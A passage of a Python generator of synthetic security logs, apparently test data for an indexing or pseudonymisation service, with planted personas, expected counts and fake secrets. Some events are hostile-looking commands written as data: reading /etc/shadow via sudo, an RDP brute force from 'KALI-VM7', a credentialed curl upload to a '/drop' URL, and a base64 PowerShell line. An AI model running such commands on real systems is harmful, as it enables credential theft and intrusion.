        """Fixed events and background, merged slice by slice."""
        starts = [END - dt.timedelta(days=days) + i * SLICE for i in range(int(dt.timedelta(days=days) / SLICE))]
        service = 0.1
        cum = list(itertools.accumulate(self.load(t) + service for t in starts))
        buffers = (self.win, self.sysmon, self.osq, self.syslog, self.ad)
        fixed = [sorted(b, key=lambda x: x[0]) for b in buffers]
        done = [0] * len(buffers)
        before = 0

        def upto(t):
            for i, (b, f) in enumerate(zip(buffers, fixed)):
                k = done[i]
                while k < len(f) and (t is None or f[k][0] < t):
                    k += 1
                b.extend(f[done[i]:k])
                done[i] = k
        for b in buffers:
            b.clear()
        with Output(out) as o:
            for t, c in zip(starts, cum):
                upto(t + SLICE)
                n = int(rows * c / cum[-1])
                share = self.load(t) / (self.load(t) + service)
                for _ in range(n - before):
                    self.demo_event(t, share)
                before = n
                o.write(self)
            upto(None)
            o.write(self)

    def personas(self):
        at = lambda h, m=0, s=0, day=14: dt.datetime(2026, 12, day, h, m, s, self.r.randrange(10**6), tzinfo=UTC)  # noqa: E731
        a = self.people["alice.johnson"]
        # Alice, Windows
        self.logon_failed(at(8, 58, 40), "WS-0142", "ALICE.JOHNSON", "127.0.0.1", "WS-0142", 2)
        self.logon(at(8, 58, 52), "WS-0142", "alice.johnson", 2, "127.0.0.1", "WS-0142", package="Negotiate")
        self.logon(at(9, 4, 10), "SRV-FILE01", "alice.johnson", 3, a["ip"], domain="CORP.EXAMPLE.COM")
        self.explicit(at(9, 20), "WS-0142", "alice.johnson", a["upn"], "SRV-FILE01", domain="-")
        self.logoff(at(17, 45), "SRV-FILE01", "alice.johnson")
        self.created(at(9, 12), "WS-0142", "alice.johnson", "powershell", f'powershell.exe -File "C:\\Users\\alice.johnson\\scripts\\sync.ps1" -Owner {a["mail"]}', "C:\\Windows\\explorer.exe")
        self.sysmon_process(at(9, 12, 1), "WS-0142", "alice.johnson", "powershell", 'powershell.exe -File "C:\\Users\\alice.johnson\\scripts\\sync.ps1"')
        self.sysmon_process(at(9, 14), "WS-0142", "alice.johnson", "teams", '"C:\\Users\\alice.johnson\\AppData\\Local\\Microsoft\\Teams\\current\\Teams.exe"')
        self.sysmon_net(at(9, 12, 3), "WS-0142", a["ip"], "alice.johnson", "powershell", "198.51.100.24", 443, "api.example.com")
        # Alice, Linux and macOS
        pid = self.ssh(at(9, 30), "web01", "alice.johnson", a["ip"])
        self.ssh_session(at(9, 30, 1), "web01", "alice.johnson", pid, True)
        self.ssh(at(9, 41), "pgsql01", "alice.johnson", a["ip"], "password", ok=False)
        self.sudo(at(9, 33), "web01", "alice.johnson", "/usr/bin/systemctl restart nginx")
        self.ssh_session(at(11, 2), "web01", "alice.johnson", pid, False)
        self.osq_process(at(9, 33), "web01", "alice.johnson", "/usr/bin/sudo", "sudo systemctl restart nginx", root=True)
        self.osq_process(at(9, 35), "web01", "alice.johnson", "/usr/bin/git", "git -C /home/alice.johnson/repo pull", image="git", env="HOME=/home/alice.johnson USER=alice.johnson LANG=C.UTF-8")
        self.osq_socket(at(9, 35, 1), "web01", "alice.johnson", "connect", "/usr/bin/ssh", "198.51.100.60", 22)
        self.osq_mac(at(18, 20), "mac-0104", "alice.johnson", "/Applications/zoom.us.app/Contents/MacOS/zoom.us", "/Applications/zoom.us.app/Contents/MacOS/zoom.us --user-data /Users/alice.johnson/Library/zoom")
        # Only a SID: added to a local group on a server that could not resolve it
        self.member_added(at(10, 15), "SRV-RDP01", "Remote Desktop Users", self.people["priya.raman"]["sid"], "-", by=None)
        # Brute force: 25 failures in 5 minutes, then success
        t = at(13, 10)
        for i in range(25):
            self.logon_failed(t + dt.timedelta(seconds=12 * i), "SRV-RDP01", "david.chen", "203.0.113.77", "KALI-VM7")
        self.logon(t + dt.timedelta(seconds=12 * 25), "SRV-RDP01", "david.chen", 3, "203.0.113.77", "KALI-VM7", package="NTLM", version=3)
        # One Linux server in all four event sources; nothing else mentions app01 or 10.20.2.21
        app, addr = "app01", self.LINUX["app01"][3]
        self.logon(at(14, 0), "SRV-FILE01", "svc.deploy", 3, addr, "APP01", package="NTLM")
        self.sysmon_net(at(14, 1), "WS-0148", "10.20.4.148", "frank.miller", "curl", addr, 8443, f"{app}.{FQDN}")
        self.osq_process(at(14, 2), app, "svc.deploy", "/opt/app/bin/release", "/opt/app/bin/release --target app01", own_file=True, image="bash")
        self.osq_socket(at(14, 2, 5), app, "svc.deploy", "connect", "/opt/app/bin/release", "10.20.2.12", 5432)
        self.ssh(at(14, 3), app, "liam.murphy", "10.20.4.153")
        self.ssh(at(14, 4), "web01", "svc.deploy", addr)
        # One address in three spellings: plain, IPv4-mapped; and IPv6 compressed and written out
        self.logon(at(14, 10), "SRV-FILE01", "liam.murphy", 3, "::ffff:10.20.9.9")
        self.ssh(at(14, 11), "pgsql01", "liam.murphy", "10.20.9.9")
        self.ssh(at(14, 12), "pgsql01", "liam.murphy", "2001:db8:20::909")
        self.sysmon_net(at(14, 13), "WS-0153", "2001:db8:20:0:0:0:0:909", "liam.murphy", "curl", "2001:db8:99::10", 443, "cdn.example.com")
        # Renamed account: same SID, two logon names
        old = RENAMED_FROM[0]
        self.logon(at(9, 1), "SRV-FILE01", "maria.lopez", 3, "10.20.4.145", name=old)
        self.logon(at(9, 45, day=15), "SRV-FILE01", "maria.lopez", 3, "10.20.4.145")
        self.logon(at(10, 5, day=16), "SRV-FILE01", "maria.lopez", 3, "10.20.4.145")

    def coverage(self):
        """One of everything else, so that every column is filled whatever N is; and the secrets."""
        r, w = self.r, self.when
        # authentication
        self.logon(w(), "WS-0147", ("S-1-5-18", "SYSTEM", "NT AUTHORITY"), 5, package="Negotiate")
        self.logon(w(), "WS-0147", ("S-1-5-90-0-1", "DWM-1", "Window Manager"), 2, package="Negotiate")
        self.logon(w(), "WS-0147", ("S-1-5-96-0-0", "UMFD-0", "Font Driver Host"), 2, package="Negotiate")
        self.logon(w(), "SRV-DC01", ("S-1-5-7", "ANONYMOUS LOGON", "NT AUTHORITY"), 3, "10.20.4.99", "SCANNER01", package="NTLM")
        self.logon(w(), "SRV-RDP01", "carol.white", 10, "10.20.4.147", "SRV-RDP01", package="Negotiate", version=3)
        self.logon(w(), "WS-0147", "carol.white", 9, "::1", package="Negotiate", TargetOutboundUserName="adm.jwalker", TargetOutboundDomainName="CORP")
        self.logon(w(), "SRV-SQL01", "svc.deploy", 3, "10.20.1.32", TransmittedServices=f"HTTP/SRV-APP01.{FQDN}")
        self.logon(w(), "SRV-FILE01", "adm.jwalker", 3, "2001:db8:20::160", package="Kerberos")
        self.logon_failed(w(), "SRV-DC01", "backupadmin", "203.0.113.45", "WIN-TEST", sub="0xc0000064", domain="-")
        self.logon_failed(w(), "SRV-DC01", "karen.silva", "10.20.4.152", "WS-0152", sub="0xc0000072")
        self.logon_failed(w(), "SRV-DC01", "grace.kim", "10.20.4.149", "WS-0149", sub="0xc0000234")
        self.explicit(w(), "WS-0147", "carol.white", "adm.jwalker", "SRV-DC01", "::1")
        self.logoff(w(), "SRV-FILE01", "bob.smith")
        self.ssh(w(), "pgsql01", "carol.white", "10.20.4.147")
        self.ssh(w(), "pgsql01", "backupadmin", "203.0.113.45", "password", ok=False, invalid=True)
        self.ssh(w(), "web01", "root", "198.51.100.200", "password", ok=False)
        self.ssh_session(w(), "pgsql01", "liam.murphy", 4410, False)
        self.sudo(w(), "pgsql01", "liam.murphy", "/usr/bin/psql -U postgres", target="postgres")
        self.sudo(w(), "web01", "liam.murphy", "/opt/app/bin/release --check", target="svc.deploy")
        self.sudo(w(), "web01", "grace.kim", "/usr/bin/cat /etc/shadow", error="user NOT in sudoers")
        self.sudo(w(), "web01", "bob.smith", "/usr/bin/apt update", error="3 incorrect password attempts")
        self.sudo(w(), "web01", "carol.white", "/usr/sbin/usermod -aG docker frank.miller")
        self.sudo(w(), "web01", "carol.white", f"/usr/bin/env DB_PASSWORD={self.secret()} /opt/app/migrate.sh")
        # a computer account; a local account (domain = the machine)
        self.logon(w(), "SRV-DC01", (COMPUTER_SIDS["WS-0147"], "WS-0147$", "CORP.EXAMPLE.COM"), 3, "10.20.4.147")
        self.logon(w(), LOCAL_HOST, LOCAL_USER, 2, "127.0.0.1", LOCAL_HOST, package="Negotiate")
        self.logon(w(), "WS-0147", "carol.white", 9, "::1", package="Negotiate", TargetOutboundUserName=LOCAL_USER, TargetOutboundDomainName=LOCAL_HOST)
        self.explicit(w(), LOCAL_HOST, LOCAL_USER, "carol.white", "SRV-FILE01")
        self.created(w(), LOCAL_HOST, LOCAL_USER, "cmd", f"runas /user:{LOCAL_HOST}\\{LOCAL_USER} cmd.exe", "C:\\Windows\\explorer.exe", target=LOCAL_USER)
        self.sysmon_process(w(), LOCAL_HOST, LOCAL_USER, "cmd", f"cmd.exe /c ping -n 1 SRV-DC01 && net use \\\\10.20.1.20\\share && type \\\\SRV-FILE01.{FQDN}\\public\\readme.txt")
        self.account(w(), 4722, LOCAL_USER, by=LOCAL_USER, host=LOCAL_HOST)
        self.account(w(), 4725, LOCAL_USER, by=None, host=LOCAL_HOST)
        # built-in local account: a well-known name and RID, but the SID is that of the machine
        self.logon(w(), LOCAL_HOST, (LOCAL_SID + "-500", "Administrator", LOCAL_HOST), 2, "127.0.0.1", LOCAL_HOST, package="Negotiate")
        self.logon(w(), "SRV-DC01", (DOMAIN_SID + "-500", "Administrator", "CORP"), 2, "127.0.0.1", "SRV-DC01", package="Negotiate")
        self.member_added(w(), LOCAL_HOST, "Kiosk Users", self.people[LOCAL_USER]["sid"], "-", by=LOCAL_USER)
        # near misses: they look like addresses or names of machines and are not (NEAR_MISSES)
        self.sysmon_process(w(), "WS-0147", "carol.white", "sqlbackup", "sqlbackup.exe --version 1.2.3.4 --min-os 10.0.22621.3085 --policy-oid 1.3.6.1.4.1.311.2.1.12 --since 14.12.2026 --at 09:12:33", version="10.2.0.1")
        self.sysmon_process(w(), "WS-0147", "carol.white", "powershell", "powershell.exe [Convert]::FromBase64String($a); [Ops]::Add(1); C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\csc.exe")
        self.log("unmapped_events", w(), "web01", "kernel", None, 6, "[ 1.402911] ixgbe 0000:03:00.0: firmware version 3.1.4.1, std::chrono::seconds, bus 03:00:00")
        self.osquery("unmapped_events", w(), "web01", "pack_endpoint_interface_details", {"interface": "eth0", "mac": "02:42:ac:11:00:02", "type": "1", "mtu": "1500"})
        self.log("unmapped_events", w(), "web01", "kernel", None, 6, "eth0: link up, hwaddr 02:42:ac:11:00:02, addr 10.20.2.11/24, gw fe80::1%eth0, loopback 127.0.0.1 and ::1, any 0.0.0.0")
        self.device_ids.add("02:42:ac:11:00:02")
        # process_activity
        self.created(w(), "WS-0147", "carol.white", "cmd", "cmd.exe /c runas /user:CORP\\adm.jwalker mmc.exe", "C:\\Windows\\explorer.exe", target="adm.jwalker", elevation="%%1937", label="S-1-16-12288")
        self.created(w(), "WS-0147", None, "svchost", SYS32 + "svchost.exe -k netsvcs -p", SYS32 + "services.exe", target=("S-1-5-20", "0x3e4"), elevation="%%1936", label="S-1-16-16384")
        cmd = f'net user nina.patel {self.secret(10)} /add /domain /fullname:"Nina Patel"'
        self.created(w(), "SRV-DC01", "adm.jwalker", "net", cmd, SYS32 + "cmd.exe", elevation="%%1937", label="S-1-16-12288")
        self.sysmon_process(w(), "SRV-DC01", "adm.jwalker", "net", cmd, integrity="High", rule="technique_id=T1136.002,technique_name=Domain Account")
        self.sysmon_process(w(), "WS-0148", "frank.miller", "curl", f'curl.exe -H "Authorization: Bearer {self.secret(40)}" https://api.example.com/v1/export', parent="powershell")
        self.sysmon_process(w(), "SRV-SQL01", "NT AUTHORITY\\SYSTEM", "sqlbackup", f"sqlbackup.exe --server=SRV-SQL01 --password={self.secret()} --out=D:\\backup", parent="svchost", cwd=SYS32, integrity="System")
        self.sysmon_process(w(), "WS-0146", "bob.smith", "cmd", f"cmd.exe /c curl -u bob.smith:{self.secret()} https://files.example.com/drop")
        self.osq_process(w(), "pgsql01", "liam.murphy", "/usr/bin/mysqldump", f"mysqldump --user=backup --password={self.secret()} claims", image="mysqldump")
        aws = "".join(r.choice("abcdefghijkmnpqrstuvwxyzABCDEFGHJKLMNPQRSTUVWXYZ23456789/+") for _ in range(39)) + "Q"
        akid = "AKIA" + "".join(r.choice("ABCDEFGHJKLMNPQRSTUVWXYZ234567") for _ in range(16))
        self.secrets += [aws, akid]
        self.osq_process(w(), "web01", "frank.miller", "/usr/bin/bash", "bash deploy.sh", env=f"HOME=/home/frank.miller USER=frank.miller AWS_ACCESS_KEY_ID={akid} AWS_SECRET_ACCESS_KEY={aws}")
        self.osq_process(w(), "web01", "frank.miller", "/usr/bin/psql", f"psql postgres://reporting:{self.secret()}@pgsql01:5432/claims", image="psql")
        self.osq_process(w(), "web01", "carol.white", "/usr/sbin/useradd", 'useradd -m -c "Oscar Lindqvist" -s /bin/bash oscar.lindqvist', image="useradd", root=True)
        self.osq_process(w(), "web01", "root", "/usr/sbin/logrotate", "/usr/sbin/logrotate /etc/logrotate.conf", cwd="/", parent=("/usr/sbin/cron", "/usr/sbin/CRON -f"))
        self.osq_mac(w(), "mac-0109", "carol.white", "/usr/bin/ssh", "ssh liam.murphy@web01", image="ssh", team="", signing="com.apple.ssh")
        self.osq_mac(w(), "mac-0109", "carol.white", "/usr/bin/ssh", "ssh liam.murphy@web01", event="exit", image="ssh", exit_code="255", team="", signing="com.apple.ssh")
        # network_activity
        self.sysmon_net(w(), "WS-0147", "10.20.4.147", "NT AUTHORITY\\NETWORK SERVICE", "svchost", "224.0.0.251", 5353, proto="udp", initiated=False, portname="mdns")
        self.sysmon_net(w(), "WS-0148", "2001:db8:20::148", "frank.miller", "curl", "2001:db8:99::10", 443, "cdn.example.com")
        self.osq_socket(w(), "pgsql01", "root", "bind", "/usr/bin/postgres", "", 0, local="0.0.0.0", lport=5432)
        self.osq_socket(w(), "pgsql01", "root", "accept", "/usr/sbin/sshd", "10.20.4.147", 51514, lport=22)
        self.osq_socket(w(), "web01", "frank.miller", "connect", "/usr/bin/curl", "203.0.113.150", 8443, image="curl-linux", status="failed")
        self.osq_open_socket(w(), "web01", "frank.miller")
        # account_change
        self.account(w(), 4720, "nina.patel")
        self.account(w(), 4720, "paula.fischer", HomeDirectory="\\\\SRV-FILE01\\home$\\paula.fischer", HomePath="H:", ScriptPath="logon.cmd",
                     ProfilePath="\\\\SRV-FILE01\\profiles$\\paula.fischer", UserWorkstations="WS-0170,WS-0171", PasswordLastSet="12/14/2026 9:12:33 AM",
                     AccountExpires="12/31/2027 12:00:00 AM", SidHistory=f"{OLD_DOMAIN_SID}-5203")
        for eid, who in ((4722, "nina.patel"), (4725, "karen.silva"), (4726, "quentin.dubois")):
            self.account(w(), eid, who)
        self.account(w(), 4740, "grace.kim", by=None)
        self.member_added(w(), "SRV-DC01", "GRP-VPN-Users", self.people["bob.smith"]["sid"], self.dn("Bob Smith"))
        self.member_added(w(), "SRV-RDP01", "Administrators", self.people["carol.white"]["sid"], "-")
        self.useradd(w(), "web01", "oscar.lindqvist")
        self.useradd(w(), "pgsql01", "nina.patel")
        self.usermod(w(), "web01", "frank.miller")
        self.log("account_change", w(), "pgsql01", "usermod", 5120, 86, "lock user 'karen.silva' password", self.SD)
        self.log("account_change", w(), "pgsql01", "usermod", 5121, 86, "change user 'karen.silva' shell from '/bin/bash' to '/sbin/nologin'", self.SD)
        self.log("account_change", w(), "pgsql01", "userdel", 5122, 86, "delete user 'quentin.dubois'", self.SD)
        # no route
        self.special_logon(w(), "SRV-DC01", "adm.jwalker")
        self.log_cleared(w(), "WS-0147", "carol.white")
        self.sysmon_file(w(), "WS-0149", "grace.kim")
        self.sysmon_event("unmapped_events", w(), "WS-0149", 22, 5, "DnsQuery", {
            "RuleName": "-", "UtcTime": self.utc(START), "ProcessGuid": self.sysmon_guid("WS-0149"), "ProcessId": "8120", "QueryName": "login.example.com", "QueryStatus": "0",
            "QueryResults": "::ffff:198.51.100.80;", "Image": IMAGES["outlook"][0], "User": "CORP\\grace.kim"})
        self.osquery("unmapped_events", w(), "web01", "pack_endpoint_users", {
            "uid": "20108", "gid": "20108", "username": "bob.smith", "description": "Bob Smith", "directory": "/home/bob.smith", "shell": "/bin/bash", "uuid": ""})
        self.osquery("unmapped_events", w(), "web01", "pack_endpoint_logged_in_users", [
            {"type": "user", "user": "bob.smith", "tty": "pts/1", "host": "10.20.4.146", "time": "1797235200", "pid": "4711"},
            {"type": "user", "user": "carol.white", "tty": "pts/2", "host": "10.20.4.147", "time": "1797235260", "pid": "4790"}])
        self.log("unmapped_events", w(), "web01", "kernel", None, 4, "[ 8123.402911] TCP: request_sock_TCP: Possible SYN flooding on port 443. Sending cookies.")
        self.log("unmapped_events", w(), "web01", "CRON", 7001, 78, "(carol.white) CMD (/home/carol.white/bin/rotate.sh)")
        self.log("unmapped_events", w(), "web01", "sshd", 7002, 86, "Disconnected from user bob.smith 10.20.4.146 port 40222")
        self.log("unmapped_events", w(), "web01", "sshd", 7003, 86, "Connection closed by authenticating user liam.murphy 10.20.4.153 port 40991 [preauth]")
        self.log("unmapped_events", w(), "pgsql01", "sshd", 7004, 85, "pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.4.149  user=grace.kim", self.SD)
        self.log("unmapped_events", w(), "pgsql01", "systemd-logind", 702, 38, "New session 42 of user carol.white.", self.SD)

    def useradd(self, t, host, who):
        uid, pid = self.people[who]["uid"], self.r.randint(1000, 60000)
        self.log("unmapped_events", t, host, "useradd", pid, 86, f"new group: name={who}, GID={uid}", self.SD)
        self.log("account_change", t, host, "useradd", pid, 86, f"new user: name={who}, UID={uid}, GID={uid}, home=/home/{who}, shell=/bin/bash, from=/dev/pts/1", self.SD)

    def usermod(self, t, host, who, group="docker"):
        pid = self.r.randint(1000, 60000)
        self.log("account_change", t, host, "usermod", pid, 86, f"add '{who}' to group '{group}'", self.SD)
        self.log("unmapped_events", t, host, "usermod", pid, 86, f"add '{who}' to shadow group '{group}'", self.SD)

    def noise(self, t=None, who=None):
        """One background event; with t and who: of the population."""
        r, demo = self.r, who is not None
        t = t or self.when()
        who = who or r.choice(self.background)
        p, lin = self.people[who], self.pick("linux_pick") if demo else r.choice(["web01", "pgsql01"])
        server = (lambda: self.pick("servers")) if demo else (lambda: r.choice(["SRV-FILE01", "SRV-DC01"]))
        site = (lambda: r.choice(["mail", "mail", "login", "cdn", "files", "api"]) + ".example.com") if demo else (lambda: "mail.example.com")
        rare = 0.03 if demo else 1  # lockouts and group changes, relative to the small default set
        doc = f"C:\\Users\\{who}\\Documents\\{r.choice(['plan', 'notes', 'budget'])}.xlsx"
        kinds = [
            (20, lambda: self.logon(t, server(), who, 3, p["ip"])),
            (4, lambda: self.logon(t, p["host"], who, 2, "127.0.0.1", p["host"], package="Negotiate")),
            (12, lambda: self.logoff(t, server(), who)),
            (3, lambda: self.logon_failed(t, p["host"], who, "127.0.0.1", p["host"], 2)),
            (2, lambda: self.explicit(t, p["host"], who, "svc.sqlbackup", "SRV-SQL01")),
            (12, lambda: self.created(t, p["host"], who, "outlook", f'"{IMAGES["outlook"][0]}" /safe "{doc}"', "C:\\Windows\\explorer.exe")),
            (12, lambda: self.sysmon_process(t, p["host"], who, r.choice(["cmd", "powershell"]), f'cmd.exe /c copy "{doc}" \\\\SRV-FILE01\\home$\\{who}\\', parent="outlook")),
            (12, lambda: self.sysmon_net(t, p["host"], p["ip"], who, r.choice(["teams", "outlook"]), f"198.51.100.{r.randint(20, 90)}", 443, site())),
            (6, lambda: self.ssh(t, lin, who, p["ip"])),
            (3, lambda: self.sudo(t, lin, who, r.choice(["/usr/bin/apt update", "/usr/bin/journalctl -u nginx", "/usr/bin/tail /var/log/syslog"]))),
            (8, lambda: self.osq_process(t, lin, who, "/usr/bin/git", f"git -C /home/{who}/repo fetch", image="git")),
            (6, lambda: self.osq_socket(t, lin, who, "connect", "/usr/bin/curl", f"203.0.113.{r.randint(100, 200)}", 443, image="curl-linux")),
            (2, lambda: self.special_logon(t, "SRV-DC01", "adm.jwalker")),
            (1, lambda: self.sysmon_file(t, p["host"], who)),
            (rare, lambda: self.account(t, 4740, who, by=None)),
            (rare, lambda: self.member_added(t, "SRV-DC01", r.choice(["GRP-VPN-Users", "GRP-Finance-RW"]), p["sid"], self.dn(p["full"]))),
            (1, lambda: self.log("unmapped_events", t, lin, "CRON", r.randint(1000, 60000), 78, "pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)")),
        ]
        r.choices([k for _, k in kinds], [n for n, _ in kinds])[0]()

    # ------------------------------------------------ output
    def write(self, out):
        with Output(out) as o:
            return "\n".join(o.write(self)).lower()

    def text(self):
        """The events made so far, as text, in lower case."""
        return "\n".join(rec if isinstance(rec, str) else line(rec) for rows in (self.win, self.sysmon, self.osq, self.syslog, self.ad) for _, rec in rows).lower()

    def planted(self, written):
        """written: the source files. Only values that occur in them are listed."""
        everyone = [p for p in self.people.values() if p["uid"] < 30000 + SAMPLE]
        full = lambda h: f"{h}.{FQDN}"  # noqa: E731
        machines = [p["host"] for p in everyone] + list(SERVERS) + list(self.LINUX) + ["SRV-APP01", "WS-0171", "mac-0104", "mac-0109", GATEWAY[0]]
        outside = ["KALI-VM7", "WIN-TEST", "SCANNER01"] + [h + ".example.com" for h in ("api", "cdn", "mail", "login", "files")] + [C2_HOST]
        ips = set(re.findall(r"(?<![0-9a-z.])(?:10\.20|192\.0\.2|198\.51\.100|203\.0\.113|224\.0)\.[0-9.]*[0-9]", written)) | set(re.findall(r"2001:db8:[0-9a-f:]*[0-9a-f]|fe80::1", written))
        old_logon, old_full = RENAMED_FROM
        sid = lambda n: self.people[n]["sid"]  # noqa: E731
        sensitive = {
            "username": sorted([p["logon"] for p in everyone] + [old_logon] + GUESSED),
            "sid": sorted([p["sid"] for p in everyone] + [f"{OLD_DOMAIN_SID}-{n}" for n in (5112, 5109, 5203)] + list(COMPUTER_SIDS.values()) + [LOCAL_SID]),
            "person_name": sorted([p["full"] for p in everyone] + [old_full]),
            "email": sorted([p["mail"] for p in everyone] + [p["upn"] for p in everyone] + [f"{old_logon}@{MAIL}", f"{old_logon}@{FQDN}"]),
            "hostname": sorted({h for m in machines for h in (m, full(m))} | set(outside)),
            "ip": sorted(ips),
            "device_id": sorted(self.device_ids),
            "address_part": ["Austin HQ", "Dublin"],
        }
        short = set(self.linux)  # so short that they occur by chance in the text of an index
        sensitive["hostname"] = [h for h in sensitive["hostname"] if h not in short]
        return {
            "sensitive": {c: [v for v in vs if v.lower() in written] for c, vs in sensitive.items()},
            "short_hostnames": sorted(short),
            "never_revealable": self.secrets,
            "row_counts": {t: {**c, "total": sum(c.values())} for t, c in sorted(self.counts.items())},
            "personas": {
                "search": {"src_endpoint_ip": "ip", "device_hostname": "hostname", "note": "clear host names and addresses below: get the index of the value from /v1/index with this class, filter on <column>_idx"},
                "note": "Counts are rows whose *_idx equals the index of the value. They do not depend on --rows.",
                "same_user_everywhere": {
                    "username": "alice.johnson", "sid": sid("alice.johnson"), "person_name": "Alice Johnson", "email": f"alice.johnson@{MAIL}",
                    "spellings": ["alice.johnson", "ALICE.JOHNSON", "CORP\\alice.johnson", f"alice.johnson@{FQDN}"],
                    "rows_by_user_name_idx": {
                        "authentication": {"windows_security": 5, "syslog": 4},
                        "process_activity": {"windows_security": 1, "windows_sysmon": 2, "osquery": 3},
                        "network_activity": {"windows_sysmon": 1, "osquery": 1},
                        "user_directory": {"active_directory": 1}},
                    "rows_by_actor_user_name_idx": {"authentication": {"windows_security": 1}},
                    "rows_by_user_sid_idx": {"authentication": {"windows_security": 3}, "process_activity": {"windows_security": 1}, "user_directory": {"active_directory": 1}},
                },
                "sid_only": {
                    "sid": sid("priya.raman"), "table": "account_change", "event_code": "4732", "device_hostname": f"SRV-RDP01.{FQDN}",
                    "rows_by_user_sid_idx": {"account_change": {"windows_security": 1}, "user_directory": {"active_directory": 1}},
                    "user_name_is_null": True, "resolves_to_username": "priya.raman", "resolves_to_person_name": "Priya Raman",
                },
                "brute_force": {
                    "username": "david.chen", "src_endpoint_ip": "203.0.113.77", "device_hostname": f"SRV-RDP01.{FQDN}", "failures": 25, "successes": 1, "window_seconds": 300,
                    "rows_by_user_name_idx": {"authentication": {"windows_security": 26}, "user_directory": {"active_directory": 1}},
                },
                "renamed_user": {
                    "sid": sid("maria.lopez"), "old_username": old_logon, "new_username": "maria.lopez", "renamed_at": RENAMED_AT.strftime("%Y-%m-%dT%H:%M:%SZ"),
                    "rows_by_user_sid_idx": {"authentication": {"windows_security": 3}, "user_directory": {"active_directory": 2}},
                    "rows_by_old_user_name_idx": {"authentication": {"windows_security": 1}, "user_directory": {"active_directory": 1}},
                    "rows_by_new_user_name_idx": {"authentication": {"windows_security": 2}, "user_directory": {"active_directory": 1}},
                },
                "one_machine": {
                    "hostname": f"app01.{FQDN}", "note": "syslog and Windows log it without the domain; the operators complete it",
                    "rows": [
                        {"table": "authentication", "source": "windows_security", "column": "src_endpoint_hostname_idx", "count": 1},
                        {"table": "authentication", "source": "syslog", "column": "device_hostname_idx", "count": 1},
                        {"table": "network_activity", "source": "windows_sysmon", "column": "dst_endpoint_hostname_idx", "count": 1},
                        {"table": "network_activity", "source": "osquery", "column": "device_hostname_idx", "count": 1},
                        {"table": "process_activity", "source": "osquery", "column": "device_hostname_idx", "count": 1}],
                },
                "one_address": {
                    "ip": self.LINUX["app01"][3],
                    "rows": [
                        {"table": "authentication", "source": "windows_security", "column": "src_endpoint_ip_idx", "count": 1},
                        {"table": "authentication", "source": "syslog", "column": "src_endpoint_ip_idx", "count": 1},
                        {"table": "network_activity", "source": "windows_sysmon", "column": "dst_endpoint_ip_idx", "count": 1},
                        {"table": "network_activity", "source": "osquery", "column": "src_endpoint_ip_idx", "count": 1},
                        {"table": "network_activity", "source": "osquery", "column": "device_ip_idx", "count": 1},
                        {"table": "process_activity", "source": "osquery", "column": "device_ip_idx", "count": 1}],
                },
                "one_address_two_spellings": {
                    "ip": "10.20.9.9", "spellings": ["10.20.9.9", "::ffff:10.20.9.9"],
                    "rows": [
                        {"table": "authentication", "source": "windows_security", "column": "src_endpoint_ip_idx", "count": 1},
                        {"table": "authentication", "source": "syslog", "column": "src_endpoint_ip_idx", "count": 1}],
                },
                "one_ipv6_two_spellings": {
                    "ip": "2001:db8:20::909", "spellings": ["2001:db8:20::909", "2001:db8:20:0:0:0:0:909"],
                    "rows": [
                        {"table": "authentication", "source": "syslog", "column": "src_endpoint_ip_idx", "count": 1},
                        {"table": "network_activity", "source": "windows_sysmon", "column": "src_endpoint_ip_idx", "count": 1}],
                },
                "demo_incident": self.incident_facts(),
                "near_misses": NEAR_MISSES,
                "stays_clear": {"src_endpoint_ip_tok": ["127.0.0.1", "::1"], "user_domain_tok": ["CORP", "NT AUTHORITY"], "user_name_tok": ["SYSTEM", "DWM-1", "UMFD-0", "ANONYMOUS LOGON", "root"], "user_sid_tok": ["S-1-5-18", "S-1-5-7", "S-1-5-90-0-1", DOMAIN_SID + "-500"]},
            },
        }


def main():
    ap = argparse.ArgumentParser(description=__doc__.split("\n")[0])
    ap.add_argument("--out", required=True)
    ap.add_argument("--rows", type=int, default=2000, help="background events, added to about 270 fixed ones")
    ap.add_argument("--seed", type=int, default=7)
    ap.add_argument("--people", type=int, help=f"people added to the fixed ones, up to {MAX_PEOPLE}; the demo uses 2000")
    ap.add_argument("--days", type=int, help="days of background, at least 3, up to 2026-12-16; the demo uses 30 (default with --people)")
    a = ap.parse_args()
    demo = a.people is not None or a.days is not None
    if not 0 <= (a.people or 0) <= MAX_PEOPLE or a.days is not None and not 3 <= a.days <= 365:
        ap.error(f"--people: 0 to {MAX_PEOPLE}; --days: 3 to 365")
    g = Gen(a.seed)
    if demo:
        g.populate(a.people or 0)
    g.personas()
    g.coverage()
    g.directory()
    g.incident()
    if demo:
        g.export_population(g.new_people[:SAMPLE])
        written = g.text()
        g.export_population(g.new_people[SAMPLE:])
        g.stream(a.out, max(a.rows, 0), a.days or 30)
    else:
        for _ in range(max(a.rows, 0)):
            g.noise()
        written = g.write(a.out)
    with open(os.path.join(a.out, "planted.json"), "w", encoding="utf-8", newline="\n") as f:
        json.dump(g.planted(written), f, indent=2, sort_keys=True)
        f.write("\n")
    print(json.dumps({t: sum(c.values()) for t, c in sorted(g.counts.items())}))


if __name__ == "__main__":
    main()
